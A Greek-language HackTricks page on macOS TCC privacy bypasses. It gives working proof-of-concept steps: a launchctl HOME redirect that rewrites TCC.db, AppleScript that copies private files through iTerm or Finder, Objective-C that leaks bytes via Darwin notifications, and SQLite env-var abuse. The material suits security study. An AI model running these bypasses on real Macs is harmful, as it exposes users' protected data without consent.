# <span class="translation-source-anchor" id="macos-tcc-bypasses"></span>Παρακάμψεις TCC του macOS

{{#include ../../../../../banners/hacktricks-training.md}}

Για πληροφορίες σχετικά με την αποθήκευση των παραχωρήσεων TCC και την απόδοση αποστολέα/στόχου του Automation, δείτε την [επισκόπηση του TCC στο macOS](../index.html#identify-apple-events-sender-and-target-grants).

## <span class="translation-source-anchor" id="by-functionality"></span>Ανά λειτουργικότητα

### <span class="translation-source-anchor" id="write-bypass"></span>Παράκαμψη εγγραφής

Αυτό δεν είναι παράκαμψη, έτσι λειτουργεί απλώς το TCC: **Δεν παρέχει προστασία από την εγγραφή**. Αν το Terminal **δεν έχει άδεια ανάγνωσης της επιφάνειας εργασίας ενός χρήστη, μπορεί και πάλι να γράψει σε αυτήν**:

```shell-session
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % echo asd > Desktop/lalala
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % cat Desktop/lalala
asd
```

Το **εκτεταμένο γνώρισμα `com.apple.macl`** προστίθεται στο νέο **αρχείο** , ώστε να επιτρέπεται στην **εφαρμογή δημιουργού** να το διαβάσει.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="tcc-clickjacking"></span>ClickJacking TCC

Είναι δυνατό να **τοποθετηθεί ένα παράθυρο πάνω από την προτροπή του TCC** , ώστε ο χρήστης να την **αποδεχτεί** χωρίς να το αντιληφθεί. Μπορείτε να βρείτε ένα PoC στο [**TCC-ClickJacking**](https://github.com/breakpointHQ/TCC-ClickJacking).<sup>[[18]](#references)</sup>

<figure><img src="broken-reference" alt=""><figcaption><p><a href="https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg">https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg</a></p></figcaption></figure>

### <span class="translation-source-anchor" id="tcc-request-by-arbitrary-name"></span>Αίτημα TCC με αυθαίρετο όνομα

Ο επιτιθέμενος μπορεί να **δημιουργήσει εφαρμογές με οποιοδήποτε όνομα** (π.χ. Finder, Google Chrome...) στο **`Info.plist`** και να τις κάνει να ζητήσουν πρόσβαση σε κάποια τοποθεσία που προστατεύεται από το TCC. Ο χρήστης θα νομίζει ότι το αίτημα πρόσβασης προέρχεται από τη νόμιμη εφαρμογή.\
Επιπλέον, είναι δυνατό να **αφαιρεθεί η νόμιμη εφαρμογή από το Dock και να τοποθετηθεί εκεί η ψεύτικη**, ώστε όταν ο χρήστης κάνει κλικ στην ψεύτικη εφαρμογή (η οποία μπορεί να χρησιμοποιεί το ίδιο εικονίδιο), αυτή να μπορεί να καλέσει τη νόμιμη, να ζητήσει δικαιώματα TCC και να εκτελέσει κακόβουλο λογισμικό, κάνοντας τον χρήστη να πιστέψει ότι η νόμιμη εφαρμογή ζήτησε την πρόσβαση.<sup>[[2]](#references)</sup>

<figure><img src="https://lh7-us.googleusercontent.com/Sh-Z9qekS_fgIqnhPVSvBRmGpCXCpyuVuTw0x5DLAIxc2MZsSlzBOP7QFeGo_fjMeCJJBNh82f7RnewW1aWo8r--JEx9Pp29S17zdDmiyGgps1hH9AGR8v240m5jJM8k0hovp7lm8ZOrbzv-RC8NwzbB8w=s2048" alt="" width="375"><figcaption></figcaption></figure>

Περισσότερες πληροφορίες και PoC:


{{#ref}}
../../../macos-privilege-escalation.md
{{#endref}}

### <span class="translation-source-anchor" id="ssh-bypass"></span>Παράκαμψη SSH

Από προεπιλογή, η πρόσβαση μέσω **SSH είχε «Πλήρη πρόσβαση στον δίσκο»**. Για να την απενεργοποιήσετε, πρέπει να εμφανίζεται στη λίστα αλλά να είναι απενεργοποιημένη (η αφαίρεσή της από τη λίστα δεν καταργεί αυτά τα προνόμια):<sup>[[2]](#references)</sup>

![Αίτημα TCC με αυθαίρετο όνομα - Παράκαμψη SSH: Από προεπιλογή, η πρόσβαση μέσω SSH είχε «Πλήρη πρόσβαση στον δίσκο». Για να την απενεργοποιήσετε, πρέπει να εμφανίζεται στη λίστα αλλά να είναι απενεργοποιημένη (η αφαίρεσή της...](<../../../../../images/image (1077).png>)

Εδώ μπορείτε να βρείτε παραδείγματα για το πώς ορισμένα **κακόβουλα προγράμματα κατάφεραν να παρακάμψουν αυτήν την προστασία**:

- [https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/) <sup>[[9]](#references)</sup>

> [!CAUTION]
> Σημειώστε ότι πλέον, για να ενεργοποιήσετε το SSH, χρειάζεστε **Πλήρη πρόσβαση στον δίσκο**

### <span class="translation-source-anchor" id="handle-extensions---cve-2022-26767"></span>Χειρισμός επεκτάσεων - CVE-2022-26767

Το γνώρισμα **`com.apple.macl`** αποδίδεται σε αρχεία, ώστε να παρέχει σε **μια συγκεκριμένη εφαρμογή δικαιώματα ανάγνωσής τους.** Αυτό το γνώρισμα ορίζεται όταν **σύρετε\&και αποθέτετε** ένα αρχείο πάνω σε μια εφαρμογή, ή όταν ο χρήστης **κάνει διπλό κλικ** σε ένα αρχείο για να το ανοίξει με την **προεπιλεγμένη εφαρμογή**.

Επομένως, ένας χρήστης θα μπορούσε να **καταχωρίσει μια κακόβουλη εφαρμογή** για τον χειρισμό όλων των επεκτάσεων και να καλέσει τις Launch Services για να **ανοίξει** οποιοδήποτε αρχείο (οπότε θα δοθεί στην κακόβουλη εφαρμογή άδεια ανάγνωσής του).<sup>[[23]](#references)</sup>

### iCloud

Με το δικαίωμα **`com.apple.private.icloud-account-access`** είναι δυνατή η επικοινωνία με την υπηρεσία XPC **`com.apple.iCloudHelper`** , η οποία θα **παρέχει διακριτικά iCloud**.

Οι εφαρμογές **iMovie** και **Garageband** είχαν αυτό το δικαίωμα και άλλα που το επέτρεπαν.

Για περισσότερες **πληροφορίες** σχετικά με την εκμετάλλευση που επιτρέπει την **απόκτηση διακριτικών iCloud** μέσω αυτού του δικαιώματος, δείτε την ομιλία: [**#OBTS v5.0: «What Happens on your Mac, Stays on Apple's iCloud?!» - Wojciech Regula**](https://www.youtube.com/watch?v=_6e2LhmxVc0)<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="spotlight-importer-leakage-via-darwin-notification-names"></span>Διαρροή μέσω ονομάτων ειδοποιήσεων Darwin από εισαγωγέα Spotlight

Ένας εισαγωγέας Spotlight μπορεί να διαβάσει το αρχείο που το Spotlight παρέχει στην επανάκλησή του `GetMetadataForFile`, ακόμη κι όταν μια κανονική διεργασία χωρίς πλήρη πρόσβαση στον δίσκο δεν μπορεί να το διαβάσει. Σε αντίθεση με την [εισαγωγή κώδικα σε μια διεργασία εξουσιοδοτημένη από το TCC](../macos-tcc-credential-and-data-theft.md), αυτό απαιτεί ήδη τοπική πρόσβαση, ώστε να εγκατασταθεί ένας εισαγωγέας και να προκληθεί ένα αντίστοιχο συμβάν ευρετηρίασης Spotlight. Ο εισαγωγέας βρίσκεται σε sandbox, αλλά οι ειδοποιήσεις Darwin που περιέχουν μόνο όνομα μπορούν να μεταφέρουν byte σε έναν ακροατή εκτός αυτού του sandbox. Πρόκειται για κανάλι διαρροής δεδομένων, όχι για τρόπο απόκτησης πρόσβασης root ή αυθαίρετης πρόσβασης σε αρχεία από τον εισαγωγέα.<sup>[[24]](#references)</sup>

Δηλώστε τον τύπο αρχείου-στόχου στο `CFBundleDocumentTypes` → `LSItemContentTypes` του `Info.plist` του εισαγωγέα και, στη συνέχεια, εγκαταστήστε το πακέτο στο `~/Library/Spotlight/` ή στο `Contents/Library/Spotlight/` μιας εφαρμογής. Ελέγξτε την καταχώριση με την εντολή `mdimport -L`. Η [ενότητα εισαγωγέων Spotlight](../../../../macos-auto-start-locations.md#spotlight-plugins) περιγράφει την τοποθέτηση πακέτου και την αντιστοίχιση τύπων αρχείων. Ο εισαγωγέας λαμβάνει μόνο αρχεία για τα οποία τον επιλέγει το Spotlight· συνήθως υπερισχύει ένας ήδη υπάρχων εισαγωγέας. Στο macOS 26 Tahoe, η εντολή `mdimport -i` δεν εξανάγκαζε αξιόπιστα την άμεση αναδρομική ευρετηρίαση στις αναφερόμενες δοκιμές, ενώ η εντολή `mdimport -r ~/Library/Spotlight/Spotlight.mdimporter` ζητούσε την επανεισαγωγή των UTI που δηλώνονταν από αυτόν τον εισαγωγέα.<sup>[[24]](#references)</sup>

Για να δοκιμάσετε το κανάλι, ξεκινήστε έναν ακροατή εκτός του sandbox με την εντολή `notifyutil -w TEST_TEST_TEST` και, στη συνέχεια, δημοσιεύστε μια ειδοποίηση με τα `CFNotificationCenterGetDarwinNotifyCenter()` και αντικείμενο `NULL`, καθώς και `userInfo`. Σε αντίθεση με μια κατανεμημένη ειδοποίηση που περιλαμβάνει ωφέλιμο φορτίο `userInfo`, η ειδοποίηση Darwin περιέχει μόνο το όνομά της. Για δυαδικά δεδομένα, καταχωρίστε τον εξωτερικό ακροατή για τα δεκαδικά ονόματα `0` έως `255` χρησιμοποιώντας το `notify_register_dispatch`· αντιστοιχίστε την καταχώριση κάθε επανάκλησης στην τιμή byte της. Μέσα στο `GetMetadataForFile`, διαβάστε μόνο το `pathToFile` που παρέχεται από το Spotlight και στείλτε κάθε byte ως όνομα δεκαδικής ειδοποίησης:<sup>[[24]](#references)</sup>

```objectivec
NSData *data = readBytes(pathToFile); // helper reading Spotlight's selected file
const uint8_t *bytes = data.bytes;
for (NSUInteger i = 0; i < data.length; i++) {
    CFStringRef name = CFStringCreateWithFormat(NULL, NULL,
                                                 CFSTR("%u"), bytes[i]);
    CFNotificationCenterPostNotification(CFNotificationCenterGetDarwinNotifyCenter(),
                                         name, NULL, NULL, true);
    CFRelease(name);
}
```

Ο ακροατής ανασυνθέτει την ακολουθία byte, αντί να διαβάζει ο ίδιος το αρχείο που προστατεύεται από το TCC. Το δημοσιευμένο PoC ανέκτησε τα πρώτα 64 byte του `knowledgeC.db` από ένα τερματικό χωρίς FDA, με ενεργοποιημένο το SIP στο macOS 26. Πρόκειται για κανάλι χαμηλού εύρους ζώνης και όχι για αξιόπιστη μέθοδο μαζικής αντιγραφής: το Spotlight μπορεί να μην ευρετηριάσει ή να μην επανευρετηριάσει ένα αρχείο-στόχο, ενώ ταυτόχρονες διεργασίες εισαγωγέα μπορεί να αναμείξουν τις ροές ειδοποιήσεων. Δείτε το [macOS Sandbox Debug & Bypass](../../macos-sandbox/macos-sandbox-debug-and-bypass/) για άλλους μηχανισμούς υπέρβασης ορίων sandbox.<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="ktccserviceappleevents--automation"></span>kTCCServiceAppleEvents / Αυτοματοποίηση

Μια εφαρμογή με την άδεια **`kTCCServiceAppleEvents`** θα μπορεί να **ελέγχει άλλες εφαρμογές**. Αυτό σημαίνει ότι ενδέχεται να μπορεί να **καταχραστεί τις άδειες που έχουν παραχωρηθεί στις άλλες εφαρμογές**.<sup>[[2]](#references)</sup>

Για περισσότερες πληροφορίες σχετικά με τα Apple Scripts, δείτε:


{{#ref}}
macos-apple-scripts.md
{{#endref}}

Για παράδειγμα, αν μια εφαρμογή έχει **δικαίωμα Αυτοματισμού για το `iTerm`**, για παράδειγμα σε αυτό το παράδειγμα το **`Terminal`** έχει πρόσβαση στο iTerm:

<figure><img src="../../../../../images/image (981).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="over-iterm"></span>Για το iTerm

Το Terminal, που δεν έχει FDA, μπορεί να καλέσει το iTerm, το οποίο έχει, και να το χρησιμοποιήσει για την εκτέλεση ενεργειών:

```applescript:iterm.script
tell application "iTerm"
    activate
    tell current window
        create tab with default profile
    end tell
    tell current session of current window
        write text "cp ~/Desktop/private.txt /tmp"
    end tell
end tell
```

```bash
osascript iterm.script
```

#### <span class="translation-source-anchor" id="over-finder"></span>Για το Finder

Ή αν μια εφαρμογή έχει πρόσβαση στο Finder, θα μπορούσε να εκτελέσει ένα σκριπτ όπως αυτό:

```applescript
set a_user to do shell script "logname"
tell application "Finder"
set desc to path to home folder
set copyFile to duplicate (item "private.txt" of folder "Desktop" of folder a_user of item "Users" of disk of home) to folder desc with replacing
set t to paragraphs of (do shell script "cat " & POSIX path of (copyFile as alias)) as text
end tell
do shell script "rm " & POSIX path of (copyFile as alias)
```

## <span class="translation-source-anchor" id="by-app-behaviour"></span>Λόγω συμπεριφοράς της εφαρμογής

### CVE-2020–9934 - TCC <a href="#c19b" id="c19b"></a>

Ο δαίμονας **tccd** στον χώρο χρήστη χρησιμοποιούσε τη μεταβλητή περιβάλλοντος **`HOME`** **env** για πρόσβαση στη βάση δεδομένων χρηστών του TCC από τη διεύθυνση: **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`**

Σύμφωνα με [αυτήν την ανάρτηση στο Stack Exchange](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686) και επειδή ο δαίμονας TCC εκτελείται μέσω του `launchd` στον τομέα του τρέχοντος χρήστη, είναι δυνατό να **ελέγξει κανείς όλες τις μεταβλητές περιβάλλοντος** που του μεταβιβάζονται.<sup>[[19]](#references)</sup>\
Έτσι, ένας **επιτιθέμενος θα μπορούσε να ορίσει τη μεταβλητή περιβάλλοντος `$HOME`** στο **`launchctl`** ώστε να δείχνει σε έναν **ελεγχόμενο** **κατάλογο**, να **επανεκκινήσει** τον δαίμονα **TCC** , και στη συνέχεια να **τροποποιήσει απευθείας τη βάση δεδομένων TCC** , ώστε να εκχωρήσει στον εαυτό του **κάθε διαθέσιμο δικαίωμα TCC** χωρίς να ζητήσει ποτέ τη συγκατάθεση του τελικού χρήστη.<sup>[[1]](#references)</sup>\
PoC:

```bash
# reset database just in case (no cheating!)
$> tccutil reset All
# mimic TCC's directory structure from ~/Library
$> mkdir -p "/tmp/tccbypass/Library/Application Support/com.apple.TCC"
# cd into the new directory
$> cd "/tmp/tccbypass/Library/Application Support/com.apple.TCC/"
# set launchd $HOME to this temporary directory
$> launchctl setenv HOME /tmp/tccbypass
# restart the TCC daemon
$> launchctl stop com.apple.tccd && launchctl start com.apple.tccd
# print out contents of TCC database and then give Terminal access to Documents
$> sqlite3 TCC.db .dump
$> sqlite3 TCC.db "INSERT INTO access
                   VALUES('kTCCServiceSystemPolicyDocumentsFolder',
                   'com.apple.Terminal', 0, 1, 1,
X'fade0c000000003000000001000000060000000200000012636f6d2e6170706c652e5465726d696e616c000000000003',
                   NULL,
                   NULL,
                   'UNUSED',
                   NULL,
                   NULL,
                   1333333333333337);"
# list Documents directory without prompting the end user
$> ls ~/Documents
```

### <span class="translation-source-anchor" id="cve-2021-30761---notes"></span>CVE-2021-30761 - Σημειώσεις

Οι Σημειώσεις είχαν πρόσβαση σε τοποθεσίες που προστατεύονται από το TCC, αλλά μια νέα σημείωση **αποθηκευόταν σε μη προστατευμένη τοποθεσία**. Επομένως, ένας επιτιθέμενος μπορούσε να ζητήσει από τις Σημειώσεις να αντιγράψουν ένα προστατευμένο αρχείο σε μια σημείωση και στη συνέχεια να αποκτήσει πρόσβαση στα δεδομένα που προέκυπταν από τη μη προστατευμένη τοποθεσία:

<figure><img src="../../../../../images/image (476).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="cve-2021-30782---translocation"></span>CVE-2021-30782 - Μετατόπιση

Το δυαδικό αρχείο `/usr/libexec/lsd`, μαζί με τη βιβλιοθήκη `libsecurity_translocate`, είχε το δικαίωμα `com.apple.private.nullfs_allow`, το οποίο του επέτρεπε να δημιουργεί προσαρτήσεις **nullfs** , καθώς και το δικαίωμα `com.apple.private.tcc.allow` με **`kTCCServiceSystemPolicyAllFiles`** , ώστε να έχει πρόσβαση σε κάθε αρχείο.

Ήταν δυνατό να προστεθεί το χαρακτηριστικό καραντίνας στο "Library", να κληθεί η υπηρεσία XPC **`com.apple.security.translocation`** και, στη συνέχεια, το Library να αντιστοιχιστεί στο **`$TMPDIR/AppTranslocation/d/d/Library`** , όπου ήταν δυνατή η **πρόσβαση** σε όλα τα έγγραφα μέσα στο Library.

### <span class="translation-source-anchor" id="cve-2024-44131---fileprovider-symlink-race"></span>CVE-2024-44131 - Συνθήκη ανταγωνισμού με συμβολικό σύνδεσμο στο FileProvider

Οι εφαρμογές που αναθέτουν τις λειτουργίες αρχείων σε έναν **προνομιούχο βοηθητικό μηχανισμό** (εδώ **`fileproviderd`** / `Files.app`) αντιγράφουν ή μετακινούν στοιχεία **εκ μέρους του χρήστη**, επομένως η αντιγραφή εκτελείται με τα δικαιώματα του βοηθητικού μηχανισμού και όχι του καλούντος.

Η Jamf Threat Labs έδειξε ότι η επικύρωση του συμβολικού συνδέσμου πριν από τη λειτουργία μπορεί να υποστεί **συνθήκη ανταγωνισμού**: αντί να τοποθετήσει τον συμβολικό σύνδεσμο στο **τελευταίο** στοιχείο διαδρομής (το οποίο ελέγχεται), ο επιτιθέμενος αντικαθιστά έναν **ενδιάμεσο** κατάλογο της διαδρομής **αφού έχει ήδη ξεκινήσει η αντιγραφή**. Στη συνέχεια, ο προνομιούχος βοηθητικός μηχανισμός ακολουθεί τον σύνδεσμο που ελέγχει ο επιτιθέμενος και διαβάζει/εγγράφει σε τοποθεσίες που προστατεύονται από το TCC **χωρίς να εμφανίσει ποτέ προτροπή**.<sup>[[5]](#references)</sup>

Οι κατάλογοι που **δεν** προστατεύονται από ένα τυχαίο UUID στη διαδρομή τους (για παράδειγμα `~/Library/Mobile Documents/com~apple~CloudDocs`) είναι οι ευκολότεροι στόχοι, επειδή ο επιτιθέμενος μπορεί να προβλέψει ολόκληρη τη διαδρομή για την εκτέλεση της συνθήκης ανταγωνισμού.

> [!TIP]
> Αυτό είναι το γενικό μοτίβο που πρέπει να αναζητάτε: **κάθε προνομιούχα διεργασία που επιλύει μια διαδρομή περισσότερες από μία φορές** (έλεγχος και έπειτα χρήση ή `rename()`/`copyfile()` που επιλύουν χωριστά την πηγή και τον προορισμό) μπορεί να υποστεί επίθεση με την αντικατάσταση ενός καταλόγου στη μέση της διαδρομής. Μόνο το `O_NOFOLLOW_ANY`, το `openat()` σε ένα ήδη ανοιχτό FD καταλόγου ή το `realpath()` μαζί με επανεπικύρωση κλείνουν πράγματι αυτό το χρονικό παράθυρο.

Περισσότερες πληροφορίες στην [**ανάλυση του Jamf Threat Labs**](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/).<sup>[[5]](#references)</sup>

### SQLITE_SQLLOG_DIR

Το `libsqlite3` μπορεί να μεταγλωττιστεί με το `SQLITE_ENABLE_SQLLOG`, το οποίο προσθέτει ένα άγκιστρο καταγραφής που ενεργοποιείται από μεταβλητές περιβάλλοντος ([το `test_sqllog.c` του upstream](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)):<sup>[[6]](#references)</sup>

- **`SQLITE_SQLLOG_DIR=path`** – για **κάθε βάση δεδομένων που ανοίγεται**, ένα **αντίγραφο του αρχείου της βάσης δεδομένων** και ένα αρχείο καταγραφής των εντολών SQL αποθηκεύονται στο `path` (ο κατάλογος πρέπει να υπάρχει ήδη).
- **`SQLITE_SQLLOG_REUSE_FILES=0`** – δημιουργεί **νέο αντίγραφο κάθε φορά** που ανοίγεται ή προσαρτάται μια βάση δεδομένων, αντί να επαναχρησιμοποιεί ένα υπάρχον.
- **`SQLITE_SQLLOG_CONDITIONAL`** – καταγράφει μια σύνδεση μόνο αν υπάρχει ένα αρχείο `<database>-sqllog` δίπλα στην κύρια βάση δεδομένων.

Αν μπορέσετε να εισαγάγετε αυτήν τη μεταβλητή σε μια διεργασία που έχει **FDA** και ανοίγει βάσεις δεδομένων SQLite, θα **αντιγράψει πρόθυμα αυτές τις προστατευμένες βάσεις δεδομένων** σε έναν κατάλογο που ελέγχετε. Επειδή το όνομα αρχείου προορισμού προκύπτει από δεδομένα που ελέγχει ο επιτιθέμενος, ένας **συμβολικός σύνδεσμος που έχει τοποθετηθεί στον προορισμό** μετατρέπει τον ίδιο μηχανισμό σε **αυθαίρετη εγγραφή αρχείου** με τα προνόμια της διεργασίας-στόχου.

### **SQLITE_AUTO_TRACE**

Αν οριστεί η μεταβλητή περιβάλλοντος **`SQLITE_AUTO_TRACE`** , η βιβλιοθήκη **`libsqlite3.dylib`** θα αρχίσει να **καταγράφει** όλα τα ερωτήματα SQL. Πολλές εφαρμογές χρησιμοποιούσαν αυτήν τη βιβλιοθήκη, επομένως ήταν δυνατό να καταγραφούν όλα τα ερωτήματά τους SQLite.<sup>[[22]](#references)</sup>

Αρκετές εφαρμογές της Apple χρησιμοποιούσαν αυτήν τη βιβλιοθήκη για να αποκτούν πρόσβαση σε πληροφορίες που προστατεύονται από το TCC.

```bash
# Set this env variable everywhere
launchctl setenv SQLITE_AUTO_TRACE 1
```

### <span class="translation-source-anchor" id="hunting-for-env-var-driven-file-writes"></span>Αναζήτηση για εγγραφές αρχείων που ενεργοποιούνται από μεταβλητές περιβάλλοντος

Οι δύο προηγούμενες καταχωρίσεις είναι παραδείγματα της ίδιας γενικής τεχνικής, και αξίζει να αναζητήσουμε κι άλλα: **τα framework που φορτώνονται σε εφαρμογές με προνόμια TCC συχνά εκθέτουν μεταβλητές περιβάλλοντος για αποσφαλμάτωση/καταγραφή, οι οποίες κάνουν τη διεργασία να δημιουργεί ένα αρχείο σε διαδρομή που ελέγχει ο καλών**.

Ροή εργασίας για να τα εντοπίσετε:

1. Επιλέξτε έναν στόχο με FDA ή άλλο σημαντικό δικαίωμα TCC (`Music`, `TV`, `Terminal`, πράκτορες MDM...) και καταγράψτε τα framework με τα οποία συνδέεται (`otool -L`, `vmmap`).
2. Αναζητήστε στα framework συμβολοσειρές `getenv`: `strings -a /System/Library/Frameworks/<X>.framework/<X> | grep -iE '^[A-Z0-9_]{6,}$'`.
3. Ορίστε τις υποψήφιες μεταβλητές μέσω του `launchctl setenv NAME /path/you/control`, εκκινήστε την εφαρμογή και παρακολουθήστε τι κάνει στο σύστημα αρχείων με το `fs_usage -w -f filesys <pid>` ή το `sudo fs_usage | grep <path>`.
4. Αν η διεργασία **δημιουργήσει ή μετονομάσει** ένα αρχείο στον κατάλογό σας, έχετε έναν μηχανισμό εγγραφής: ορίστε ως προορισμό έναν συμβολικό σύνδεσμο (ή κάντε επίθεση με αγώνα δρόμου σε έναν ενδιάμεσο κατάλογο, όπως στο παραπάνω CVE-2024-44131) για να το ανακατευθύνετε στο `~/Library/Application Support/com.apple.TCC/TCC.db`.

> [!TIP]
> Δύο πράγματα περιορίζουν αυτό. Πρώτον, οι μεταβλητές **`DYLD_*` αγνοούνται για δυαδικά αρχεία με hardened runtime** , εκτός αν η εφαρμογή διαθέτει το [δικαίωμα `com.apple.security.cs.allow-dyld-environment-variables`](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables) («μια λογική τιμή που υποδεικνύει αν η εφαρμογή μπορεί να επηρεαστεί από μεταβλητές περιβάλλοντος του δυναμικού συνδέτη, τις οποίες μπορείτε να χρησιμοποιήσετε για να εισαγάγετε κώδικα στη διεργασία της εφαρμογής») — δείτε επίσης το [Notarization: το hardened runtime](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/). Δεύτερον, η Apple αφαιρεί τις επιμέρους μεταβλητές αποσφαλμάτωσης των framework μόλις αναφερθούν, επομένως μια μεταβλητή που λειτουργούσε σε μια έκδοση του macOS συχνά απουσιάζει στην επόμενη. Αν μια εφαρμογή αρνείται σιωπηρά να εκκινηθεί αφού ορίσετε μία, θεωρήστε ότι αυτή η μεταβλητή έχει ήδη φιλτραριστεί.<sup>[[7]](#references)[[8]](#references)</sup>

Δείτε το [Παραβίαση του macOS Dyld και DYLD_INSERT_LIBRARIES](../../../macos-proces-abuse/macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md) για το αντίστοιχο τέχνασμα με μεταβλητές του συνδέτη.

### <span class="translation-source-anchor" id="apple-remote-desktop"></span>Απομακρυσμένη επιφάνεια εργασίας Apple

Ως root, θα μπορούσατε να ενεργοποιήσετε αυτή την υπηρεσία και ο **παράγοντας ARD θα έχει πλήρη πρόσβαση στον δίσκο** , κάτι που θα μπορούσε στη συνέχεια να αξιοποιήσει καταχρηστικά ένας χρήστης, ώστε να τον κάνει να αντιγράψει μια νέα **βάση δεδομένων TCC χρήστη**.

## <span class="translation-source-anchor" id="by-nfshomedirectory"></span>Μέσω του **NFSHomeDirectory**

Το TCC χρησιμοποιεί μια βάση δεδομένων στον φάκελο HOME του χρήστη για να ελέγχει την πρόσβαση σε πόρους που αφορούν συγκεκριμένα τον χρήστη, στη διαδρομή **$HOME/Library/Application Support/com.apple.TCC/TCC.db**.\
Επομένως, αν ο χρήστης καταφέρει να επανεκκινήσει το TCC με μια μεταβλητή περιβάλλοντος $HOME που δείχνει σε **διαφορετικό φάκελο**, θα μπορούσε να δημιουργήσει μια νέα βάση δεδομένων TCC στο **/Library/Application Support/com.apple.TCC/TCC.db** και να ξεγελάσει το TCC ώστε να παραχωρήσει οποιαδήποτε άδεια TCC σε οποιαδήποτε εφαρμογή.

> [!TIP]
> Σημειώστε ότι η Apple χρησιμοποιεί τη ρύθμιση που είναι αποθηκευμένη στο προφίλ του χρήστη, στο χαρακτηριστικό **`NFSHomeDirectory`** , για την **τιμή του `$HOME`**, οπότε, αν παραβιάσετε μια εφαρμογή με άδεια τροποποίησης αυτής της τιμής (**`kTCCServiceSystemPolicySysAdminFiles`**), μπορείτε να **αξιοποιήσετε καταχρηστικά** αυτή την επιλογή για να παρακάμψετε το TCC.

### [CVE-2020–9934 - TCC](#c19b) <a href="#c19b" id="c19b"></a>

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility"></span>[CVE-2020-27937 - Βοηθητικό πρόγραμμα καταλόγου](#cve-2020-27937-directory-utility-1)

### CVE-2021-30970 - Powerdir

Το **πρώτο POC** χρησιμοποιεί το [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/) και το [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/) για να τροποποιήσει τον φάκελο **HOME** του χρήστη.

1. Λάβετε ένα blob _csreq_ για την εφαρμογή-στόχο.
2. Τοποθετήστε ένα πλαστό αρχείο _TCC.db_ με την απαιτούμενη πρόσβαση και το blob _csreq_ .
3. Εξαγάγετε την εγγραφή του χρήστη στις Υπηρεσίες καταλόγου με το [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/).
4. Τροποποιήστε την εγγραφή στις Υπηρεσίες καταλόγου για να αλλάξετε τον αρχικό κατάλογο του χρήστη.
5. Εισαγάγετε την τροποποιημένη εγγραφή στις Υπηρεσίες καταλόγου με το [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/).
6. Σταματήστε το _tccd_ του χρήστη και επανεκκινήστε τη διεργασία.

Το δεύτερο POC χρησιμοποίησε το **`/usr/libexec/configd`** , το οποίο διέθετε το `com.apple.private.tcc.allow` με τιμή `kTCCServiceSystemPolicySysAdminFiles`.\
Ήταν δυνατή η εκτέλεση του **`configd`** με την επιλογή **`-t`** , οπότε ένας εισβολέας μπορούσε να καθορίσει ένα **προσαρμοσμένο Bundle προς φόρτωση**. Επομένως, το exploit **αντικαθιστά** τη μέθοδο **`dsexport`** και **`dsimport`** για την αλλαγή του αρχικού καταλόγου του χρήστη με έγχυση κώδικα στο **`configd`**.

Για περισσότερες πληροφορίες, δείτε την [**αρχική αναφορά**](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/).<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="by-process-injection"></span>Μέσω έγχυσης διεργασίας

Υπάρχουν διάφορες τεχνικές για την έγχυση κώδικα σε μια διεργασία και την κατάχρηση των προνομίων TCC της:


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

Επιπλέον, η συνηθέστερη μέθοδος έγχυσης διεργασίας που εντοπίστηκε για την παράκαμψη του TCC είναι μέσω **προσθηκών (φόρτωση βιβλιοθήκης)**.\
Οι πρόσθετες λειτουργικές μονάδες είναι συνήθως επιπλέον κώδικας με τη μορφή βιβλιοθηκών ή αρχείων plist, που **φορτώνεται από την κύρια εφαρμογή** και εκτελείται στο πλαίσιό της. Επομένως, αν η κύρια εφαρμογή είχε πρόσβαση σε αρχεία που περιορίζονται από το TCC (μέσω παραχωρημένων δικαιωμάτων ή δικαιωμάτων entitlements), **θα είχε πρόσβαση και ο προσαρμοσμένος κώδικας**.

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility-1"></span>CVE-2020-27937 - Βοηθητικό πρόγραμμα καταλόγου

Η εφαρμογή `/System/Library/CoreServices/Applications/Directory Utility.app` είχε το δικαίωμα entitlement **`kTCCServiceSystemPolicySysAdminFiles`**, φόρτωνε πρόσθετες λειτουργικές μονάδες με επέκταση **`.daplug`** και **δεν είχε ενεργοποιημένο το hardened runtime** .

Για να αξιοποιηθεί κακόβουλα αυτό το CVE, το **`NFSHomeDirectory`** **αλλάζει** (καταχρώμενοι το προηγούμενο δικαίωμα entitlement), ώστε να **αναληφθεί ο έλεγχος της βάσης δεδομένων TCC του χρήστη** και να παρακαμφθεί το TCC.

Για περισσότερες πληροφορίες, δείτε την [**αρχική αναφορά**](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/).<sup>[[12]](#references)</sup>

### CVE-2020-29621 - Coreaudiod

Το δυαδικό αρχείο **`/usr/sbin/coreaudiod`** είχε τα δικαιώματα entitlement `com.apple.security.cs.disable-library-validation` και `com.apple.private.tcc.manager`. Το πρώτο **επέτρεπε την έγχυση κώδικα** και το δεύτερο παρείχε πρόσβαση στη **διαχείριση του TCC**.

